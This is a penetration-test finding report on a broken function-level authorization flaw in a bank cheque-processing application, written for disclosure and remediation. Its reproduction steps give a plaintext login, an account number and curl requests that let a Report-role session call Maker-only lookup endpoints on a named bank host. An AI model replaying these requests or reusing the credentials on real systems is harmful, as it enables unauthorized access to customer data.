# CAND-08 — BFLA: GetAccountDetails & GetApplicableCycle Accessible by All Roles

## Summary
**CVSS 3.1: 7.1 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid Report/Checker session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (masked customer names, cycle config)
- Integrity: Low (read-only)
- Availability: None

---

## Summary
The Data Enrichment lookup endpoints (`GetAccountDetails`, `GetApplicableCycle`) are **Maker-only functions** in the UI, but **all authenticated roles** (Maker, Checker, Report) can call them and retrieve data. Report role has no Data Enrichment page in its nav, yet calls these endpoints successfully.

---

## Affected Endpoints
| Endpoint | Purpose | UI Access | API Access (All Roles) |
|----------|---------|-----------|------------------------|
| `POST /Inward/Inward/GetAccountDetails` | Account → Customer name lookup | Maker only | ✅ Maker, Checker, Report |
| `POST /Inward/Inward/GetApplicableCycle` | Cycle configuration lookup | Maker only | ✅ Maker, Checker, Report |

---

## Steps to Reproduce

**Step 1 — Login as Report (C54369 / ModiModi@007) — no Data Enrichment page in nav:**
```bash
python3 cp_login.py C54369 "ModiModi@007"
```

**Step 2 — Get dashboard token and stamp DataEnrichment page:**
```bash
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/Dashboard" \
  -b cookies.txt

curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Inward/Inward/DataEnrichment"
```

**Step 3 — Call GetAccountDetails:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/GetAccountDetails" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "accountNo=309001485046"
```

**Expected (vulnerable) — HTTP 200:**
```json
{
  "success": true,
  "customerNames": [
    "KXXX XXXXXXX XXXXXXXXX XXX XXXXXXXX XXX XXXXXXXXXX XXXXXXX XXXXXXXXI",
    "SXXXXXXXXX XXXXXXXXXXX XXXXX_XXO"
  ]
}
```

**Step 4 — Call GetApplicableCycle:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/GetApplicableCycle" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "clearingDate=2026-12-04&clearingType=14&amountRangeId=1"
```
```json
{"success":true,"cycles":[{"value":"C3","text":"C3"}]}
```

---

## Verification
- **Report role** (no Data Enrichment UI) → returns masked customer names
- **Maker role** (has Data Enrichment UI) → identical response
- **Invalid account** → `{"success":false,"message":"The account does not exist."}`
- **All 3 roles** return identical responses

---

## Impact
- **Cross-role PII leak** — masked but identifiable customer names
- **Business logic bypass** — Report role accesses Maker-only enrichment functions
- **Reconnaissance** — account enumeration via `accountNo` parameter

---

## Root Cause
Same systemic issue: page-level nav-stamp enforces UI, but AJAX endpoints lack role checks.

---

## Remediation
1. Add `[Authorize(Roles = "Maker")]` to `GetAccountDetails` and `GetApplicableCycle`
3. Implement resource-based authorization for Data Enrichment functions
3. Validate caller role matches function ownership

---

## References
- Validation record: `state/validations/CAND-08.json`
- Related: CAND-06 (systemic BFLA), CAND-10 (UpdateCorrection BFLA)
- Evidence: `recon/acct_maker.txt`, `acct_report.txt`, `cp_account.py`